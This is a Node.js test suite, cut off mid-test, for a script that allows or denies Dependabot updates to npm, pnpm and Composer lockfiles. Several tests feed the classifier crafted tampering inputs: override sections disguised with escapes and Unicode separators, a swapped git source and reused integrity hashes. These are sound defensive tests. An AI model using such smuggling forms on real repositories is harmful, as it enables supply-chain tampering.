import assert from 'node:assert/strict';
import { appendFileSync, chmodSync, cpSync, mkdtempSync, mkdirSync, readFileSync, renameSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { spawnSync } from 'node:child_process';
import test from 'node:test';
import { classifyDependabotUpdate } from '../scripts/classify-dependabot-update.mjs';

const fixtures = resolve('tests/fixtures/dependabot');

function json(path) {
	return JSON.parse(readFileSync(path, 'utf8'));
}

function writeJson(path, value) {
	writeFileSync(path, `${JSON.stringify(value, null, 2)}\n`);
}

function scenario(ecosystem, mutate, { includePnpm = false } = {}) {
	const root = mkdtempSync(join(tmpdir(), `dependabot-${ecosystem}-`));
	const baseDir = join(root, 'base');
	const headDir = join(root, 'head');
	cpSync(join(fixtures, ecosystem, 'base'), baseDir, { recursive: true });
	cpSync(baseDir, headDir, { recursive: true });
	if (ecosystem === 'npm' && ! includePnpm) {
		rmSync(join(baseDir, 'pnpm-lock.yaml'), { force: true });
		rmSync(join(headDir, 'pnpm-lock.yaml'), { force: true });
	}
	mutate(headDir, baseDir);
	return {
		baseDir,
		headDir,
		cleanup: () => rmSync(root, { recursive: true, force: true }),
	};
}

function pnpmScenario(mutate) {
	return scenario('npm', mutate, { includePnpm: true });
}

function npmUpdate(headDir, version) {
	const manifestPath = join(headDir, 'package.json');
	const lockPath = join(headDir, 'package-lock.json');
	const manifest = json(manifestPath);
	const lock = json(lockPath);
	manifest.devDependencies['example-linter'] = version;
	lock.packages[''].devDependencies['example-linter'] = version;
	lock.packages['node_modules/example-linter'].version = version;
	lock.packages['node_modules/example-linter'].resolved = `https://registry.npmjs.org/example-linter/-/example-linter-${version}.tgz`;
	writeJson(manifestPath, manifest);
	writeJson(lockPath, lock);
}

function npmTransitiveUpdate(headDir, version) {
	const lockPath = join(headDir, 'package-lock.json');
	const lock = json(lockPath);
	const beforeIntegrity = lock.packages['node_modules/example-parser'].integrity;
	const afterIntegrity = `sha512-${Buffer.alloc(64, 1).toString('base64')}`;
	lock.packages['node_modules/example-parser'].version = version;
	lock.packages['node_modules/example-parser'].resolved = `https://registry.npmjs.org/example-parser/-/example-parser-${version}.tgz`;
	lock.packages['node_modules/example-parser'].integrity = afterIntegrity;
	writeJson(lockPath, lock);
	return { beforeIntegrity, afterIntegrity };
}

function escapeRegExp(value) {
	return value.replace(/[.*+?^${}()|[\]\\]/gu, '\\$&');
}

function pnpmUpdate(headDir, name, from, to, beforeIntegrity = null, afterIntegrity = null) {
	const path = join(headDir, 'pnpm-lock.yaml');
	let lock = readFileSync(path, 'utf8');
	const identity = `${name}@${from}`;
	const identityPattern = new RegExp(`(^|[\\s('"])${escapeRegExp(identity)}(?=[:()\\s'"]|$)`, 'gmu');
	lock = lock.replace(identityPattern, (match, boundary) => `${boundary}${name}@${to}`);
	const keys = [name, `'${name}'`, `\"${name}\"`].map(escapeRegExp).join('|');
	const referencePattern = new RegExp(`^([ \\t]*(?:${keys}):[ \\t]+)${escapeRegExp(from)}(?=$|[ \\t(])`, 'gmu');
	lock = lock.replace(referencePattern, (match, prefix) => `${prefix}${to}`);
	if (beforeIntegrity !== null && beforeIntegrity !== afterIntegrity) {
		lock = lock.replace(beforeIntegrity, afterIntegrity);
	}
	writeFileSync(path, lock);
}

function composerUpdate(headDir, version) {
	const manifestPath = join(headDir, 'composer.json');
	const lockPath = join(headDir, 'composer.lock');
	const manifest = json(manifestPath);
	const lock = json(lockPath);
	manifest['require-dev']['vendor/tester'] = version;
	lock['content-hash'] = 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb';
	lock['packages-dev'][0].version = version;
	lock['packages-dev'][0].source.reference = 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb';
	lock['packages-dev'][0].dist.reference = 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb';
	lock['packages-dev'][0].dist.url = 'https://api.github.com/repos/vendor/tester/zipball/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb';
	writeJson(manifestPath, manifest);
	writeJson(lockPath, lock);
}

function composerDirect(root, { name = 'vendor/tester', version, specifier, reference, source = true }) {
	const manifestPath = join(root, 'composer.json');
	const lockPath = join(root, 'composer.lock');
	const manifest = json(manifestPath);
	const lock = json(lockPath);
	manifest['require-dev'] = { [name]: specifier };
	const record = lock['packages-dev'][0];
	record.name = name;
	record.version = version;
	if (source) {
		record.source = {
			type: 'git',
			url: `https://github.com/${name}.git`,
			reference,
		};
	} else {
		delete record.source;
	}
	record.dist = {
		type: 'zip',
		url: `https://api.github.com/repos/${name}/zipball/${reference}`,
		reference,
		shasum: '',
	};
	writeJson(manifestPath, manifest);
	writeJson(lockPath, lock);
}

function codes(evidence) {
	return evidence.reasons.map(({ code }) => code);
}

function classifyPnpm(fixture, policy = {}) {
	return classifyDependabotUpdate({
		...fixture,
		repository: 'JJJ/post-type-switcher',
		policy: { ...policy, sync_pnpm_lock: true },
	});
}

test('allows a bounded npm development patch and emits stable evidence', () => {
	const fixture = scenario('npm', (head) => npmUpdate(head, '2.3.5'));
	try {
		const result = classifyDependabotUpdate(fixture);
		assert.equal(result.decision, 'allow');
		assert.equal(result.ecosystem, 'npm');
		assert.deepEqual(result.changed_files, ['package-lock.json', 'package.json']);
		assert.deepEqual(result.updates, [{ name: 'example-linter', from: '2.3.4', to: '2.3.5', level: 'patch', direct: true }]);
		assert.deepEqual(result.reasons, []);
	} finally {
		fixture.cleanup();
	}
});

test('allows only the exact synchronized pnpm lock under explicit policy', () => {
	const fixture = pnpmScenario((head) => {
		const integrity = npmTransitiveUpdate(head, '1.1.1');
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
	});
	try {
		const denied = classifyDependabotUpdate(fixture);
		assert.equal(denied.decision, 'deny');
		assert.ok(codes(denied).includes('unexpected_path_changed'));

		const missingEnrollment = classifyDependabotUpdate({ ...fixture, policy: { sync_pnpm_lock: true } });
		assert.equal(missingEnrollment.decision, 'deny');
		assert.ok(codes(missingEnrollment).includes('invalid_pnpm_enrollment'));
		const allowed = classifyPnpm(fixture);
		assert.equal(allowed.decision, 'allow');
		assert.deepEqual(allowed.changed_files, ['package-lock.json', 'pnpm-lock.yaml']);
		const synchronized = readFileSync(join(fixture.headDir, 'pnpm-lock.yaml'), 'utf8');
		assert.match(synchronized, /nested-example-parser@1\.1\.0/u);
		assert.match(synchronized, /example-parser@1\.1\.0-rc\.1/u);
	} finally {
		fixture.cleanup();
	}
});

test('rejects pnpm drift in overlapping package names and prerelease identities', () => {
	for (const [before, after] of [
		['nested-example-parser@1.1.0', 'nested-example-parser@1.1.1'],
		['example-parser@1.1.0-rc.1', 'example-parser@1.1.1-rc.1'],
	]) {
		const fixture = pnpmScenario((head) => {
			const integrity = npmTransitiveUpdate(head, '1.1.1');
			pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
			const path = join(head, 'pnpm-lock.yaml');
			writeFileSync(path, readFileSync(path, 'utf8').replaceAll(before, after));
		});
		try {
			const result = classifyPnpm(fixture);
			assert.equal(result.decision, 'deny');
			assert.ok(codes(result).includes('pnpm_lock_mismatch'));
		} finally {
			fixture.cleanup();
		}
	}
});

test('rejects a partial npm update when the prior package version remains', () => {
	const fixture = pnpmScenario((head, base) => {
		for (const root of [base, head]) {
			const path = join(root, 'package-lock.json');
			const lock = json(path);
			lock.packages['node_modules/example-linter/node_modules/example-parser'] = {
				...lock.packages['node_modules/example-parser'],
			};
			writeJson(path, lock);
		}
		const integrity = npmTransitiveUpdate(head, '1.1.1');
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
	});
	try {
		const result = classifyPnpm(fixture);
		assert.equal(result.decision, 'deny');
		assert.ok(codes(result).includes('pnpm_lock_partial_update'));
	} finally {
		fixture.cleanup();
	}
});

test('rejects synchronized updates with unmapped npm record changes', () => {
	for (const recordChange of [
		{ dependencies: { 'example-linter': '2.3.4' } },
		{ engines: { node: '>=20' }, peerDependencies: { 'example-linter': '^2.3.4' } },
	]) {
		const fixture = pnpmScenario((head) => {
			const integrity = npmTransitiveUpdate(head, '1.1.1');
			const path = join(head, 'package-lock.json');
			const lock = json(path);
			Object.assign(lock.packages['node_modules/example-parser'], recordChange);
			writeJson(path, lock);
			pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
		});
		try {
			const result = classifyPnpm(fixture);
			assert.equal(result.decision, 'deny');
			assert.ok(codes(result).includes('pnpm_lock_unmapped_record_change'));
		} finally {
			fixture.cleanup();
		}
	}
});

test('allows package license metadata that does not alter the synchronized graph', () => {
	const fixture = pnpmScenario((head) => {
		const integrity = npmTransitiveUpdate(head, '1.1.1');
		const path = join(head, 'package-lock.json');
		const lock = json(path);
		lock.packages['node_modules/example-parser'].license = 'MIT';
		writeJson(path, lock);
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
	});
	try {
		assert.equal(classifyPnpm(fixture).decision, 'allow');
	} finally {
		fixture.cleanup();
	}
});

test('rejects duplicate npm paths moving through one pnpm identity', () => {
	const fixture = pnpmScenario((head, base) => {
		for (const root of [base, head]) {
			const path = join(root, 'package-lock.json');
			const lock = json(path);
			lock.packages['node_modules/example-linter/node_modules/example-parser'] = {
				...lock.packages['node_modules/example-parser'],
			};
			writeJson(path, lock);
		}
		const integrity = npmTransitiveUpdate(head, '1.1.1');
		const path = join(head, 'package-lock.json');
		const lock = json(path);
		Object.assign(lock.packages['node_modules/example-linter/node_modules/example-parser'], lock.packages['node_modules/example-parser']);
		writeJson(path, lock);
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
	});
	try {
		const result = classifyPnpm(fixture);
		assert.equal(result.decision, 'deny');
		assert.ok(codes(result).includes('pnpm_lock_ambiguous_update'));
	} finally {
		fixture.cleanup();
	}
});

test('rejects every pnpm override or patch section declaration', () => {
	for (const addSection of [
		(lock) => lock.replace('\npackages:\n', '\noverrides:\n  example-linter>example-parser: 1.1.0\n\npackages:\n'),
		(lock) => lock.replace('\npackages:\n', '\noverrides: {example-linter>example-parser: 1.1.0}\n\npackages:\n'),
		(lock) => lock.replace('\npackages:\n', "\n'overrides':\n  example-parser@<1.1.0: 1.1.0\n\npackages:\n"),
		(lock) => lock.replace('\npackages:\n', '\noverrides: \n# pinned:\n  example-linter>example-parser: 1.1.0\n\npackages:\n'),
		(lock) => lock.replace('\npackages:\n', '\noverrides: {}\n\npackages:\n'),
		(lock) => lock.concat('\n"patchedDependencies":\n  example-parser@1.1.0: patches/example-parser.patch\n'),
		(lock) => lock.replace('\npackages:\n', '\n? overrides\n: {example-linter>example-parser: 1.1.0}\n\npackages:\n'),
		(lock) => lock.replace('\npackages:\n', '\n!!str overrides: {example-linter>example-parser: 1.1.0}\n\npackages:\n'),
		(lock) => lock.replace('\npackages:\n', '\n&override-key overrides: {example-linter>example-parser: 1.1.0}\n\npackages:\n'),
		(lock) => lock.replace('\npackages:\n', '\n"\\x6Fverrides": {example-linter>example-parser: 1.1.0}\n\npackages:\n'),
		(lock) => lock.concat('\n"patched\\u0044ependencies":\n  example-parser@1.1.1: patches/example-parser.patch\n'),
		...['\r', '\u0080', '\u0085', '\u009F', '\u2028', '\u2029', '\uFEFF'].map((separator) => (lock) => lock.replace(
			'  excludeLinksFromLockfile: false',
			`  excludeLinksFromLockfile: false${separator}overrides:${separator}  example-parser: 1.1.0`,
		)),
		(lock) => `%YAML 1.2\n---\n${lock}`,
		(lock) => lock.replace('\npackages:\n', '\ncatalogs: {}\n\npackages:\n'),
		(lock) => lock.replace('\npackages:\n', '\nsettings:\n  autoInstallPeers: true\n\npackages:\n'),
	]) {
		const fixture = pnpmScenario((head, base) => {
			for (const root of [base, head]) {
				const path = join(root, 'pnpm-lock.yaml');
				writeFileSync(path, addSection(readFileSync(path, 'utf8')));
			}
			const integrity = npmTransitiveUpdate(head, '1.1.1');
			pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
		});
		try {
			const result = classifyPnpm(fixture);
			assert.equal(result.decision, 'deny');
			assert.ok(codes(result).some((code) => [
				'pnpm_lock_unsupported_section',
				'pnpm_lock_noncanonical_character',
			].includes(code)));
		} finally {
			fixture.cleanup();
		}
	}
});

test('rejects pnpm locks that are not valid UTF-8', () => {
	const fixture = pnpmScenario((head, base) => {
		const integrity = npmTransitiveUpdate(head, '1.1.1');
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
		for (const root of [base, head]) {
			appendFileSync(join(root, 'pnpm-lock.yaml'), Buffer.from([0x80]));
		}
	});
	try {
		const result = classifyPnpm(fixture);
		assert.equal(result.decision, 'deny');
		assert.ok(codes(result).includes('invalid_lockfile'));
	} finally {
		fixture.cleanup();
	}
});

test('rejects a leading byte-order mark in the updated pnpm lock', () => {
	const fixture = pnpmScenario((head) => {
		const integrity = npmTransitiveUpdate(head, '1.1.1');
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
		const path = join(head, 'pnpm-lock.yaml');
		writeFileSync(path, Buffer.concat([Buffer.from([0xEF, 0xBB, 0xBF]), readFileSync(path)]));
	});
	try {
		const result = classifyPnpm(fixture);
		assert.equal(result.decision, 'deny');
		assert.ok(codes(result).includes('pnpm_lock_noncanonical_character'));
	} finally {
		fixture.cleanup();
	}
});

test('rejects a partial pnpm update when an npm alias retains the prior version', () => {
	const fixture = pnpmScenario((head, base) => {
		for (const root of [base, head]) {
			const path = join(root, 'package-lock.json');
			const lock = json(path);
			lock.packages['node_modules/example-linter'].dependencies['example-parser-alias'] = 'npm:example-parser@1.1.0';
			lock.packages['node_modules/example-parser-alias'] = {
				...lock.packages['node_modules/example-parser'],
				name: 'example-parser',
			};
			writeJson(path, lock);
		}
		const integrity = npmTransitiveUpdate(head, '1.1.1');
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
	});
	try {
		const result = classifyPnpm(fixture);
		assert.equal(result.decision, 'deny');
		assert.ok(codes(result).includes('pnpm_lock_partial_update'));
	} finally {
		fixture.cleanup();
	}
});

test('rejects a stale package identity in a peer-suffixed importer', () => {
	const fixture = pnpmScenario((head, base) => {
		for (const root of [base, head]) {
			const path = join(root, 'pnpm-lock.yaml');
			writeFileSync(path, readFileSync(path, 'utf8').replace('        version: 2.3.4', '        version: 2.3.4(example-parser@1.1.0)'));
		}
		const integrity = npmTransitiveUpdate(head, '1.1.1');
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
		const path = join(head, 'pnpm-lock.yaml');
		writeFileSync(path, readFileSync(path, 'utf8').replace('version: 2.3.4(example-parser@1.1.1)', 'version: 2.3.4(example-parser@1.1.0)'));
	});
	try {
		const result = classifyPnpm(fixture);
		assert.equal(result.decision, 'deny');
		assert.ok(codes(result).includes('pnpm_lock_stale_identity'));
	} finally {
		fixture.cleanup();
	}
});

test('pnpm synchronization fails closed for direct dependencies that also have transitive references', () => {
	const fixture = pnpmScenario((head, base) => {
		for (const root of [base, head]) {
			const path = join(root, 'pnpm-lock.yaml');
			writeFileSync(path, readFileSync(path, 'utf8').replace('  example-parser@1.1.0: {}', '  example-parser@1.1.0:\n    dependencies:\n      example-linter: 2.3.4'));
		}
		npmUpdate(head, '2.3.5');
		pnpmUpdate(head, 'example-linter', '2.3.4', '2.3.5');
	});
	try {
		const result = classifyPnpm(fixture, { allow_minor: true });
		assert.equal(result.decision, 'deny');
		assert.ok(codes(result).includes('pnpm_direct_update_unsupported'));
	} finally {
		fixture.cleanup();
	}
});

test('requires pnpm synchronization and rejects unrelated pnpm lock drift', () => {
	const stale = pnpmScenario((head) => npmTransitiveUpdate(head, '1.1.1'));
	const drifted = pnpmScenario((head) => {
		const integrity = npmTransitiveUpdate(head, '1.1.1');
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
		const path = join(head, 'pnpm-lock.yaml');
		writeFileSync(path, readFileSync(path, 'utf8').replace('  example-parser@1.1.1: {}', '  example-parser@1.1.1:\n    deprecated: unrelated'));
	});
	try {
		const withoutPolicy = classifyDependabotUpdate(stale);
		assert.equal(withoutPolicy.decision, 'deny');
		assert.ok(codes(withoutPolicy).includes('pnpm_lock_policy_required'));
		for (const fixture of [stale, drifted]) {
			const result = classifyPnpm(fixture);
			assert.equal(result.decision, 'deny');
			assert.ok(codes(result).includes('pnpm_lock_mismatch'));
		}
	} finally {
		stale.cleanup();
		drifted.cleanup();
	}
});

test('requires the npm integrity transition to match the synchronized pnpm record', () => {
	const fixture = pnpmScenario((head) => {
		const integrity = npmTransitiveUpdate(head, '1.1.1');
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1', integrity.beforeIntegrity, integrity.afterIntegrity);
	});
	try {
		assert.equal(classifyPnpm(fixture).decision, 'allow');
		const path = join(fixture.headDir, 'pnpm-lock.yaml');
		writeFileSync(path, readFileSync(path, 'utf8').replace('sha512-AQ', 'sha512-Ag'));
		const result = classifyPnpm(fixture);
		assert.equal(result.decision, 'deny');
		assert.ok(codes(result).includes('pnpm_lock_mismatch'));
	} finally {
		fixture.cleanup();
	}
});

test('rejects a pnpm version transition that reuses the prior integrity', () => {
	const fixture = pnpmScenario((head) => {
		const lockPath = join(head, 'package-lock.json');
		const beforeIntegrity = json(lockPath).packages['node_modules/example-parser'].integrity;
		npmTransitiveUpdate(head, '1.1.1');
		const lock = json(lockPath);
		lock.packages['node_modules/example-parser'].integrity = beforeIntegrity;
		writeJson(lockPath, lock);
		pnpmUpdate(head, 'example-parser', '1.1.0', '1.1.1');
	});
	try {
		const result = classifyPnpm(fixture);
		assert.equal(result.decision, 'deny');
		assert.ok(codes(result).includes('pnpm_lock_reused_integrity'));
	} finally {
		fixture.cleanup();
	}
});

test('allows a bounded Composer development patch', () => {
	const fixture = scenario('composer', (head) => composerUpdate(head, '2.3.5'));
	try {
		assert.equal(classifyDependabotUpdate(fixture).decision, 'allow');
	} finally {
		fixture.cleanup();
	}
});

test('treats Composer package names beginning with php as dependencies', () => {
	const fixture = scenario('composer', (head, base) => {
		composerDirect(base, {
			name: 'phpstan/phpstan',
			version: '2.3.4',
			specifier: '^2.3.4',
			reference: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa',
		});
		composerDirect(head, {
			name: 'phpstan/phpstan',
			version: '2.3.5',
			specifier: '^2.3.4',
			reference: 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb',
		});
	});
	try {
		assert.equal(classifyDependabotUpdate(fixture).decision, 'allow');
	} finally {
		fixture.cleanup();
	}
});

test('skips every Composer platform-package form during reachability checks', () => {
	const fixture = scenario('composer', (head, base) => {
		for (const root of [base, head]) {
			const manifestPath = join(root, 'composer.json');
			const manifest = json(manifestPath);
			for (const name of ['php', 'php-64bit', 'php-ipv6', 'php-zts', 'php-debug', 'hhvm', 'ext-json', 'lib-curl', 'composer', 'composer-plugin-api', 'composer-runtime-api']) {
				manifest['require-dev'][name] = '*';
			}
			writeJson(manifestPath, manifest);
		}
		composerUpdate(head, '2.3.5');
	});
	try {
		assert.equal(classifyDependabotUpdate(fixture).decision, 'allow');
	} finally {
		fixture.cleanup();
	}
});

test('allows bounded Composer patch-series wildcard constraints', () => {
	const fixture = scenario('composer', (head, base) => {
		composerDirect(base, {
			version: 'v7.1.0',
			specifier: '7.1.*',
			reference: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa',
		});
		composerDirect(head, {
			version: 'v7.1.2',
			specifier: '7.1.*',
			reference: 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb',
		});
	});
	try {
		assert.equal(classifyDependabotUpdate(fixture).decision, 'allow');
	} finally {
		fixture.cleanup();
	}
});

test('allows bounded Composer union constraints and rejects unmatched unions', () => {
	const allowed = [
		['8.5.54', '8.5.55'],
		['9.6.1', '9.6.2'],
	].map(([before, after]) => scenario('composer', (head, base) => {
		composerDirect(base, {
			version: before,
			specifier: '^8.5.48 || ^9.6',
			reference: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa',
		});
		composerDirect(head, {
			version: after,
			specifier: '^8.5.48 || ^9.6',
			reference: 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb',
		});
	}));
	const rejected = scenario('composer', (head, base) => {
		composerDirect(base, {
			version: '10.0.0',
			specifier: '^8.5.48 || ^9.6',
			reference: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa',
		});
		composerDirect(head, {
			version: '10.0.1',
			specifier: '^8.5.48 || ^9.6',
			reference: 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb',
		});
	});
	try {
		for (const fixture of allowed) {
			assert.equal(classifyDependabotUpdate(fixture).decision, 'allow');
		}
		assert.ok(codes(classifyDependabotUpdate(rejected)).includes('constraint_mismatch'));
	} finally {
		for (const fixture of allowed) fixture.cleanup();
		rejected.cleanup();
	}
});

test('denies changed, malformed, and non-string Composer union constraints', () => {
	const widened = scenario('composer', (head, base) => {
		composerDirect(base, {
			version: '8.5.54',
			specifier: '^8.5.48',
			reference: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa',
		});
		composerDirect(head, {
			version: '8.5.55',
			specifier: '^8.5.48 || ^9.6',
			reference: 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb',
		});
	});
	const malformed = ['^8.5.48 ||', '|| ^8.5.48', '^8.5.48 || dev-main', '^8.5.48 | ^9.6', '^8.5.48  || ^9.6', '^8.5.48\t||\t^9.6'].map((specifier) => scenario('composer', (head, base) => {
		composerDirect(base, {
			version: '8.5.54',
			specifier,
			reference: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa',
		});
		composerDirect(head, {
			version: '8.5.55',
			specifier,
			reference: 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb',
		});
	}));
	const padded = [' ^8.5.55', '^8.5.55\n', '\u00a0^8.5.55'].map((specifier) => scenario('composer', (head, base) => {
		composerDirect(base, {
			version: '8.5.54',
			specifier: '^8.5.48',
			reference: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa',
		});
		composerDirect(head, {
			version: '8.5.55',
			specifier,
			reference: 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb',
		});
	}));
	const nonString = scenario('composer', (head, base) => {
		composerDirect(base, {
			version: '8.5.54',
			specifier: '^8.5.48',
			reference: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa',
		});
		composerDirect(head, {
			version: '8.5.55',
			specifier: '^8.5.48',
			reference: 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb',
		});
		for (const root of [base, head]) {
			const manifestPath = join(root, 'composer.json');
			const manifest = json(manifestPath);
			manifest['require-dev']['vendor/tester'] = ['^8.5.48'];
			writeJson(manifestPath, manifest);
		}
	});
	try {
		assert.ok(codes(classifyDependabotUpdate(widened)).includes('unsafe_dependency_source'));
		for (const fixture of [...malformed, nonString]) {
			assert.ok(codes(classifyDependabotUpdate(fixture)).includes('constraint_mismatch'));
		}
		for (const fixture of padded) {
			assert.ok(codes(classifyDependabotUpdate(fixture)).includes('unsafe_dependency_source'));
		}
	} finally {
		widened.cleanup();
		for (const fixture of malformed) fixture.cleanup();
		for (const fixture of padded) fixture.cleanup();
		nonString.cleanup();
	}
});

test('allows unchanged npm unions and denies unsafe union forms', () => {
	const unchanged = scenario('npm', (head, base) => {
		for (const root of [base, head]) {
			const manifestPath = join(root, 'package.json');
			const lockPath = join(root, 'package-lock.json');
			const manifest = json(manifestPath);
			const lock = json(lockPath);
			manifest.devDependencies['example-linter'] = '^2.3.4 || ^3.0';
			lock.packages[''].devDependencies['example-linter'] = '^2.3.4 || ^3.0';
			writeJson(manifestPath, manifest);
			writeJson(lockPath, lock);
		}
		npmUpdate(head, '2.3.5');
		const manifestPath = join(head, 'package.json');
		const lockPath = join(head, 'package-lock.json');
		const manifest = json(manifestPath);
		const lock = json(lockPath);
		manifest.devDependencies['example-linter'] = '^2.3.4 || ^3.0';
		lock.packages[''].devDependencies['example-linter'] = '^2.3.4 || ^3.0';
		writeJson(manifestPath, manifest);
		writeJson(lockPath, lock);
	});
	const narrowed = scenario('npm', (head, base) => {
		for (const root of [base, head]) {
			const manifestPath = join(root, 'package.json');
			const lockPath = join(root, 'package-lock.json');
			const manifest = json(manifestPath);
			const lock = json(lockPath);
			manifest.devDependencies['example-linter'] = '^2.3.4 || ^3.0';
			lock.packages[''].devDependencies['example-linter'] = '^2.3.4 || ^3.0';
			writeJson(manifestPath, manifest);
			writeJson(lockPath, lock);
		}
		npmUpdate(head, '2.3.5');
	});
	const widened = scenario('npm', (head) => {
		npmUpdate(head, '2.3.5');
		const manifestPath = join(head, 'package.json');
		const lockPath = join(head, 'package-lock.json');
		const manifest = json(manifestPath);
		const lock = json(lockPath);
		manifest.devDependencies['example-linter'] = '^2.3.4 || ^3.0';
		lock.packages[''].devDependencies['example-linter'] = '^2.3.4 || ^3.0';
		writeJson(manifestPath, manifest);
		writeJson(lockPath, lock);
	});
	const rewritten = scenario('npm', (head, base) => {
		for (const root of [base, head]) {
			const manifestPath = join(root, 'package.json');
			const lockPath = join(root, 'package-lock.json');
			const manifest = json(manifestPath);
			const lock = json(lockPath);
			manifest.devDependencies['example-linter'] = '^2.3.4 || ^3.0';
			lock.packages[''].devDependencies['example-linter'] = '^2.3.4 || ^3.0';
			writeJson(manifestPath, manifest);
			writeJson(lockPath, lock);
		}
		npmUpdate(head, '2.3.5');
		const manifestPath = join(head, 'package.json');
		const lockPath = join(head, 'package-lock.json');
		const manifest = json(manifestPath);
		const lock = json(lockPath);
		manifest.devDependencies['example-linter'] = '^2.3.5 || ^3.0';
		lock.packages[''].devDependencies['example-linter'] = '^2.3.5 || ^3.0';
		writeJson(manifestPath, manifest);
		writeJson(lockPath, lock);
	});
	const malformed = ['^2.3.4 ||', '^2.3.4 || git+https://example.com/tool.git'].map((specifier) => scenario('npm', (head, base) => {
		for (const root of [base, head]) {
			const manifestPath = join(root, 'package.json');
			const lockPath = join(root, 'package-lock.json');
			const manifest = json(manifestPath);
			const lock = json(lockPath);
			manifest.devDependencies['example-linter'] = specifier;
			lock.packages[''].devDependencies['example-linter'] = specifier;
			writeJson(manifestPath, manifest);
			writeJson(lockPath, lock);
		}
		npmUpdate(head, '2.3.5');
		const manifestPath = join(head, 'package.json');
		const lockPath = join(head, 'package-lock.json');
		const manifest = json(manifestPath);
		const lock = json(lockPath);
		manifest.devDependencies['example-linter'] = specifier;
		lock.packages[''].devDependencies['example-linter'] = specifier;
		writeJson(manifestPath, manifest);
		writeJson(lockPath, lock);
	}));
	const crossed = scenario('npm', (head, base) => {
		for (const root of [base, head]) {
			const manifestPath = join(root, 'package.json');
			const lockPath = join(root, 'package-lock.json');
			const manifest = json(manifestPath);
			const lock = json(lockPath);
			manifest.devDependencies['example-linter'] = '^2.3.4 || ^3.0';
			lock.packages[''].devDependencies['example-linter'] = '^2.3.4 || ^3.0';
			writeJson(manifestPath, manifest);
			writeJson(lockPath, lock);
		}
		npmUpdate(head, '3.0.0');
		const manifestPath = join(head, 'package.json');
		const lockPath = join(head, 'package-lock.json');
		const manifest = json(manifestPath);
		const lock = json(lockPath);
		manifest.devDependencies['example-linter'] = '^2.3.4 || ^3.0';
		lock.packages[''].devDependencies['example-linter'] = '^2.3.4 || ^3.0';
		writeJson(manifestPath, manifest);
		writeJson(lockPath, lock);
	});
	try {
		assert.equal(classifyDependabotUpdate(unchanged).decision, 'allow');
		assert.equal(classifyDependabotUpdate(narrowed).decision, 'allow');
		assert.ok(codes(classifyDependabotUpdate(widened)).includes('unsafe_dependency_source'));
		assert.ok(codes(classifyDependabotUpdate(rewritten)).includes('unsafe_dependency_source'));
		for (const fixture of malformed) {
			assert.ok(codes(classifyDependabotUpdate(fixture)).includes('constraint_mismatch'));
		}
		assert.ok(codes(classifyDependabotUpdate({ ...crossed, policy: { allow_minor: true } })).includes('disallowed_version_change'));
	} finally {
		unchanged.cleanup();
		narrowed.cleanup();
		widened.cleanup();
		rewritten.cleanup();
		for (const fixture of malformed) fixture.cleanup();
		crossed.cleanup();
	}
});

test('denies non-string npm specifiers and locked versions', () => {
	const nonStringSpecifier = scenario('npm', (head, base) => {
		for (const root of [base, head]) {
			const manifestPath = join(root, 'package.json');
			const lockPath = join(root, 'package-lock.json');
			const manifest = json(manifestPath);
			const lock = json(lockPath);
			manifest.devDependencies['example-linter'] = ['^2.3.4'];
			lock.packages[''].devDependencies['example-linter'] = ['^2.3.4'];
			writeJson(manifestPath, manifest);
			writeJson(lockPath, lock);
		}
		npmUpdate(head, '2.3.5');
		const manifestPath = join(head, 'package.json');
		const lockPath = join(head, 'package-lock.json');
		const manifest = json(manifestPath);
		const lock = json(lockPath);
		manifest.devDependencies['example-linter'] = ['^2.3.4'];
		lock.packages[''].devDependencies['example-linter'] = ['^2.3.4'];
		writeJson(manifestPath, manifest);
